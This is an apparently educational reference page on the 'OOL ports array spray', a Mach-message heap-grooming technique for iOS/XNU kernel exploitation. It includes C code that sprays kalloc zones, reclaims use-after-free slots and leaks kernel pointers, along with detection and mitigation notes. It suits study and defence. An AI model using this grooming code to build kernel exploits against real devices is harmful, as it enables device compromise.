# OOL ports array spray

> Sending Mach messages with an out-of-line ports descriptor forces the kernel to `kalloc` an array of `ipc_port *` pointers, a controllable allocation used to groom kalloc zones, reallocate freed objects, and leak/control kernel pointers.

## Mechanism

!!! note "Why an OOL ports descriptor is a heap-shaping primitive"
    A Mach message body can carry *descriptors* — typed entries that the
    kernel interprets specially when the message crosses the user/kernel
    boundary. One of them is `MACH_MSG_OOL_PORTS_DESCRIPTOR` (the
    "out-of-line ports" descriptor, type value `2`). It is described by:

    ```c
    typedef struct {
        void*                 address;      // user array of port names
        mach_msg_size_t       count;        // number of ports
        boolean_t             deallocate;
        mach_msg_copy_options_t copy;        // MACH_MSG_PHYSICAL_COPY / VIRTUAL_COPY
        mach_msg_descriptor_type_t type;     // MACH_MSG_OOL_PORTS_DESCRIPTOR
    } mach_msg_ool_ports_descriptor_t;
    ```

    When the message is sent, `ipc_kmsg_copyin_ool_ports_descriptor()`
    must translate the user-supplied array of `count` port *names* into an
    in-kernel array of `count` `ipc_port *` *pointers*. To hold that
    translated array the kernel performs a `kalloc(count * sizeof(ipc_port_t))`
    — i.e. `count * 8` bytes on a 64-bit device. The array is attached to
    the `ipc_kmsg` and lives in the kernel heap until the message is
    received (which copies the ports out and frees the array) or
    destroyed.

    Two invariants make this valuable to an attacker:

    1. **Controlled size, controlled contents.** `count` is fully
       attacker-chosen, so the allocation can be sized to land in any
       target kalloc zone (e.g. `kalloc.256` for 32 ports). The bytes are
       not opaque data — every 8-byte slot is a *kernel pointer* the
       kernel itself computed (the address of a real `ipc_port`). This is
       unusual: most spray primitives let you control data but not
       pointer-shaped kernel values.

    2. **The allocation is held, then released on demand.** The array
       persists for as long as the message sits in a port's queue, and is
       freed deterministically when you `mach_msg(MACH_RCV_MSG)` it. That
       gives precise control over *when* a hole opens and *when* it is
       refilled — the core requirement of heap feng shui.

    Because the slots are live `ipc_port` pointers, an OOL ports spray can
    do three different jobs depending on intent: reliably **reallocate** a
    freed object's slot with a known shape; **reconstruct a dangling
    port** by placing a chosen pointer where a freed `ipc_port *` used to
    be; and **leak a kernel pointer** by receiving the message back and
    reading the materialized port (its kernel address survives the round
    trip in fields like the port context).

## Walkthrough

The canonical send sequence: build a message whose body declares one OOL
ports descriptor, then `mach_msg` it into a port you own.

```c
struct ool_ports_msg {
    mach_msg_header_t          hdr;
    mach_msg_body_t            body;        // msgh_descriptor_count = 1
    mach_msg_ool_ports_descriptor_t ool;
};

mach_port_t ports[32];                       // 32 * 8 = 256 bytes -> kalloc.256
for (int i = 0; i < 32; i++)
    ports[i] = mach_task_self();             // any send right works

struct ool_ports_msg msg = {0};
msg.hdr.msgh_bits        = MACH_MSGH_BITS(MACH_MSG_TYPE_MAKE_SEND, 0)
                         | MACH_MSGH_BITS_COMPLEX;     // complex => has descriptors
msg.hdr.msgh_size        = sizeof(msg);
msg.hdr.msgh_remote_port = target;           // a port whose queue we fill
msg.body.msgh_descriptor_count = 1;

msg.ool.address  = ports;
msg.ool.count    = 32;
msg.ool.deallocate = FALSE;
msg.ool.copy     = MACH_MSG_PHYSICAL_COPY;
msg.ool.type     = MACH_MSG_OOL_PORTS_DESCRIPTOR;

kern_return_t kr = mach_msg(&msg.hdr, MACH_SEND_MSG,
                            sizeof(msg), 0, MACH_PORT_NULL,
                            MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
// kr == KERN_SUCCESS: the kernel kalloc'd a 256-byte array of ipc_port*
```

Spraying for grooming: queue many such messages so the kernel emits many
identically sized allocations back to back, filling fragmentation and
positioning the next-freed slot predictably.

```c
mach_port_t holders[1000];
for (int i = 0; i < 1000; i++) {
    mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &holders[i]);
    mach_port_insert_right(mach_task_self(), holders[i], holders[i],
                           MACH_MSG_TYPE_MAKE_SEND);
    send_ool_ports(holders[i], ports, 32);   // each call -> one kalloc.256 array
}
```

To **reclaim a freed object**, free the victim (e.g. release the last
reference to a UAF'd `ipc_port` or other kalloc-zone object), then
immediately spray OOL ports messages sized to the victim's zone. With
high probability one array lands on the freed slot; its 8-byte pointer
slots now overlap the victim's fields.

To **free the spray on demand** and re-open holes, receive the messages:

```c
mach_msg(&recv.hdr, MACH_RCV_MSG, 0, sizeof(recv),
         holders[i], MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
// receiving frees the in-kernel ipc_port* array for that message
```

??? example "How public exploits used this primitive"
    The Project Zero survey of iOS kernel exploits notes OOL ports (and
    OOL memory) descriptors as a standard grooming/reallocation tool:
    `async_wake` reallocated dangling ports via OOL sprays, `mach_portal`
    reconstructed kernel task ports, and `voucher_swap` overlapped OOL
    descriptors with voucher fields to build a read primitive. In each
    case the deterministic kalloc/free behavior of the descriptor — not
    any single bug — is what makes the heap layout reliable.

## Detection

- These are legitimate Mach messages; there is no syscall-level anomaly.
  Detection is heuristic: a process emitting a very large number of
  complex messages carrying OOL ports descriptors with large `count`
  values, especially to self-owned ports, is consistent with grooming.
- Kernel telemetry on kalloc-zone churn (rapid alloc/free of a single
  zone) correlates with spray-then-reclaim patterns.

## Mitigation

- Modern XNU isolates many object types into dedicated, type-segregated
  kalloc zones (`kalloc_type` / data-vs-pointer separation), which breaks
  the "spray a pointer-shaped array into the victim's generic zone"
  assumption by preventing a port-pointer array from sharing a zone with
  an unrelated victim object.
- Per-CPU caches, zone randomization, and PAC-signed pointers reduce the
  reliability and the value of leaked/placed pointers.

## References

- [A survey of recent iOS kernel exploits — Project Zero](https://projectzero.google/2020/06/a-survey-of-recent-ios-kernel-exploits.html)
- [iOS Jailbreak Principles — Sock Port (2): leaking a port address via Mach OOL messages](https://www.mo4tech.com/ios-jailbreak-principles-sock-port-2-leak-the-port-address-through-mach-ool-message.html)
